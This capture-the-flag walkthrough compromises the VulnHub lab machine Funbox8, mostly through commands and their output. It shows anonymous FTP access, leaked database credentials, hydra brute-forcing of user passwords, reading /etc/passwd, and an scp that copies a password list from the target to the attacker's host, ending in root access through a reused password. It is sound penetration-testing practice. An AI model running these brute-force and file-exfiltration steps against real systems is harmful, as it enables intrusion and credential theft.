---
date: 2025-05-28T15:19:32+08:00
title : 'VulnHub-Funbox8'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
$ nmap -sVC -O 192.168.31.84 -p 21,22,80 -oN nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-05-28 03:38 EDT
Nmap scan report for funbox8 (192.168.31.84)
Host is up (0.00064s latency).

PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
| ftp-syst:
|   STAT:
| FTP server status:
|      Connected to ::ffff:192.168.31.187
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 2
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| -rw-r--r--    1 0        0             633 May 22  2021 supers3cr3t
|_drwxr-xr-x    6 1006     1006         4096 May 22  2021 wordpress
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 1d:3d:bf:5a:e1:9f:bb:31:85:34:94:24:cf:0c:04:20 (RSA)
|   256 3b:e1:5c:97:5a:93:1d:9c:d5:02:e5:d8:15:a7:92:ea (ECDSA)
|_  256 d6:f2:e3:da:7e:d7:3f:94:7e:3b:5d:bc:ef:ee:49:63 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Site doesn't have a title (text/html).
MAC Address: 08:00:27:DD:50:3F (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.32 seconds

$ lftp 192.168.31.84 -u anonymous
```

密码:

```text
lftp anonymous@192.168.31.84:~> ls -la
drwxr-xr-x    3 0        118          4096 May 22  2021 .
drwxr-xr-x    3 0        118          4096 May 22  2021 ..
-rw-r--r--    1 0        0             233 May 22  2021 .s3cr3t
-rw-r--r--    1 0        0             633 May 22  2021 supers3cr3t
drwxr-xr-x    6 1006     1006         4096 May 22  2021 wordpress

$ feroxbuster -u 'http://192.168.31.84/' -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt --random-agent -x php,html,txt,zip -C 404,502,403
404      GET        9l       31w      275c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
403      GET        9l       28w      278c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET        1l        8w      379c http://192.168.31.84/index.html
200      GET        2l        6w       46c http://192.168.31.84/robots.txt
200      GET        0l        0w  7053571c http://192.168.31.84/image.jpg
200      GET        1l        8w      379c http://192.168.31.84/

$ curl http://192.168.31.84/robots.txt
DISALLOW: dirb, gobuster, etc.
ALLOW: WYSIWYG
```

所见即所得

```text
lftp anonymous@192.168.31.84:/> cat .s3cr3t
SWYgdGhlIHJhZGlhbmNlIG9mIGEgdGhvdXNhbmQgc3VucyAvIHdlcmUgdG8gYnVyc3QgYXQgb25jZSBpbnRvIHRoZSBza3kgLyB0aGF0IHdvdWxkIGJlIGxpa2UgLyB0aGUgc3BsZW5kb3Igb2YgdGhlIE1pZ2h0eSBPbmUgYW5kIEkgYW0gYmVjb21lIERlYXRoLCB0aGUgc2hhdHRlcmVyIG9mIHdvcmxkcw==

If the radiance of a thousand suns / were to burst at once into the sky / that would be like / the splendor of the Mighty One and I am become Death, the shatterer of worlds
```

这段文字源自印度史诗《薄伽梵歌》第11章，

如果一千个太阳的光芒 / 一下子冲上天空 / 那将像 / 伟大的神之辉煌，而我将成为死亡，世界的破碎者

```text
lftp anonymous@192.168.31.84:/> cat supers3cr3t
++++++++++[>+>+++>+++++++>++++++++++<<<<-]>>>++++++.>+++++++++++..----.<<++.>>-------.+..+++++++++++.<<.>>-------.+++++.++++++.-----.<<.>>-.-------------.+++++++++++++++++++.+.---.-------------.<<.>>----.+++++++++++++.----------.<<.>>++++++++++++++++.------------.---.+++++++++.<<.>>+++++++++++.----------.++++++.<<.>>++.--------------.+++..<<.>>+++++++++.-------.----------.+.+++++++++++++.+.+.-------------------.+++++++++++++.----------.<<.>>+.+++++++++++++++++.-----------------.+++++++++++++.+++++++.-----.------------.+.+++++.-------.<<.>>-----.+++.+++++++++++++++..---------------.+++++++++++++.<<++++++++++++++.------------.

brainfuck:
Look deep into nature and then you will understand everything better."
```

深入观察自然，你就会更好地理解一切

```text
lftp anonymous@192.168.31.84:/wordpress> cat wp-config.php
...
// ** MySQL-Einstellungen ** //
/**   Diese Zugangsdaten bekommst du von deinem Webhoster. **/

/**
 * Ersetze datenbankname_hier_einfuegen
 * mit dem Namen der Datenbank, die du verwenden möchtest.
 */
define( 'DB_NAME', 'wpdb' );

/**
 * Ersetze benutzername_hier_einfuegen
 * mit deinem MySQL-Datenbank-Benutzernamen.
 */
define( 'DB_USER', 'wpuser' );

/**
 * Ersetze passwort_hier_einfuegen mit deinem MySQL-Passwort.
 */
define( 'DB_PASSWORD', 'JuZhRbNNk.()' );

$ curl http://192.168.31.84/
<img src="image.jpg">                                                                                                                                                                                                                                                                                                                        <! webdesign by j.miller [jane@funbox8.ctf] >

$ hydra -l jane -P /usr/share/wordlists/rockyou-top-1000.txt ftp://funbox8.ctf -I -e nsr
[21][ftp] host: funbox8.ctf   login: jane   password: password

$ lftp funbox8.ctf -u jane
```

密码: password

```text
lftp jane@funbox8.ctf:~> ls -la
dr-x------    3 1002     1002         4096 May 22  2021 .
drwxr-xr-x    6 0        0            4096 May 22  2021 ..
-rw-r--r--    1 1002     1002          220 May 22  2021 .bash_logout
-rw-r--r--    1 1002     1002         3771 May 22  2021 .bashrc
-rw-r--r--    1 1002     1002          807 May 22  2021 .profile
drwxr-xr-x    2 1002     1002         4096 May 22  2021 backups

lftp jane@funbox8.ctf:~> ls -la
dr-x------    3 1002     1002         4096 May 22  2021 .
drwxr-xr-x    6 0        0            4096 May 22  2021 ..
-rw-r--r--    1 1002     1002          220 May 22  2021 .bash_logout
-rw-r--r--    1 1002     1002         3771 May 22  2021 .bashrc
-rw-r--r--    1 1002     1002          807 May 22  2021 .profile
drwxr-xr-x    2 1002     1002         4096 May 22  2021 backups
lftp jane@funbox8.ctf:~> cat backups/keys.txt
kJGgh-kiu65-zghku-76zzt-hgf56
llij8-fgzZ-rTzU1-ddfgz-i876S
59 bytes transferred

lftp jane@funbox8.ctf:~> cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
systemd-timesync:x:102:104:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:103:106::/nonexistent:/usr/sbin/nologin
syslog:x:104:110::/home/syslog:/usr/sbin/nologin
_apt:x:105:65534::/nonexistent:/usr/sbin/nologin
tss:x:106:111:TPM software stack,,,:/var/lib/tpm:/bin/false
uuidd:x:107:112::/run/uuidd:/usr/sbin/nologin
tcpdump:x:108:113::/nonexistent:/usr/sbin/nologin
landscape:x:109:115::/var/lib/landscape:/usr/sbin/nologin
pollinate:x:110:1::/var/cache/pollinate:/bin/false
usbmux:x:111:46:usbmux daemon,,,:/var/lib/usbmux:/usr/sbin/nologin
sshd:x:112:65534::/run/sshd:/usr/sbin/nologin
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin
john:x:1000:1000:john:/home/john:/bin/bash
lxd:x:998:100::/var/snap/lxd/common/lxd:/bin/false
ftp:x:113:118:ftp daemon,,,:/srv/ftp:/usr/sbin/nologin
jim:x:1001:1001:,,,:/home/jim:/bin/bash
jane:x:1002:1002:,,,:/home/jane:/bin/bash
jules:x:1003:1003:,,,:/home/jules:/bin/bash
2002 bytes transferred
```

爆破一下

```text
jules
jim
john

$ hydra -L user.txt -P /usr/share/wordlists/rockyou-top-1000.txt ftp://funbox8.ctf -I -e nsr
[21][ftp] host: funbox8.ctf   login: jim   password: 12345
[21][ftp] host: funbox8.ctf   login: jules password: sexylady

$ lftp funbox8.ctf -u jim
```

密码: 12345

```text
lftp jim@funbox8.ctf:~> ls -la
dr-x------    3 1001     1001         4096 May 22  2021 .
drwxr-xr-x    6 0        0            4096 May 22  2021 ..
-rw-r--r--    1 1001     1001          220 May 22  2021 .bash_logout
-rw-r--r--    1 1001     1001         3771 May 22  2021 .bashrc
-rw-r--r--    1 1001     1001          807 May 22  2021 .profile
dr-xr-xr-x    2 1001     1001         4096 May 22  2021 .ssh

$ ssh jules@funbox8.ctf
jules@funbox8.ctf's password: sexylady

jules@funbox8:~$ ls -la
total 32
drwx------ 4 jules jules 4096 May 22  2021 .
drwxr-xr-x 6 root  root  4096 May 22  2021 ..
drwx------ 2 jules jules 4096 May 22  2021 .backups
-rw------- 1 jules jules   10 May 22  2021 .bash_history
-rw-r--r-- 1 jules jules  220 May 22  2021 .bash_logout
-rw-r--r-- 1 jules jules 3771 May 22  2021 .bashrc
drwx------ 2 jules jules 4096 May 22  2021 .cache
-rw-r--r-- 1 jules jules  807 May 22  2021 .profile
jules@funbox8:~$ cd .backups/

jules@funbox8:~/.backups$ ls -la
total 136660
drwx------ 2 jules jules      4096 May 22  2021 .
drwx------ 4 jules jules      4096 May 22  2021 ..
-r-------- 1 jules jules 139921517 May 22  2021 .bad-passwds
-r-------- 1 jules jules         0 May 22  2021 .forbidden-passwds
-r-------- 1 jules jules       562 May 22  2021 .good-passwd
-r-------- 1 jules jules         0 May 22  2021 .very-bad-passwds

jules@funbox8:~/.backups$ scp .bad-passwds dingtom@192.168.31.187:/home/dingtom
$ hydra -l john -P .bad-passwds ftp://funbox8.ctf -I -e nsr
[21][ftp] host: funbox8.ctf   login: john   password: zhnmju!!!

john@funbox8:~$ ls -la
total 28
dr-x------ 4 john john 4096 May 22  2021 .
drwxr-xr-x 6 root root 4096 May 22  2021 ..
-rw-r--r-- 1 john john  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 john john 3771 Feb 25  2020 .bashrc
drwx------ 2 john john 4096 May 22  2021 .cache
-rw-r--r-- 1 john john  807 Feb 25  2020 .profile
drwx------ 2 john john 4096 May 22  2021 .todo
john@funbox8:~$ cd .todo/
john@funbox8:~/.todo$ ls
todo.list
john@funbox8:~/.todo$ ls -la
total 12
drwx------ 2 john john 4096 May 22  2021 .
dr-x------ 4 john john 4096 May 22  2021 ..
-rwx------ 1 john john  131 May 22  2021 todo.list
john@funbox8:~/.todo$ cat todo.list
1. Install LAMP
2. Install MAIL-System
3. Install Firewall
4. Install Plesk
5. Chance R00TPASSWD, because it's the same right now.

root@funbox8:~# cat root.flag
|~~          |           |              |    |              |
|--|   ||/~\ |~~\/~\\/o  | |   ||/~\ /~~|/~\ |~~\|/~\/~//~~||_//~/|/~\
|   \_/||   ||__/\_//\o  |__\_/||   |\__|   ||__/|   \/_\__|| \\/_|

created by @0815R2d2.

Congrats ! I look forward to see this on my twitter-account :-)
```
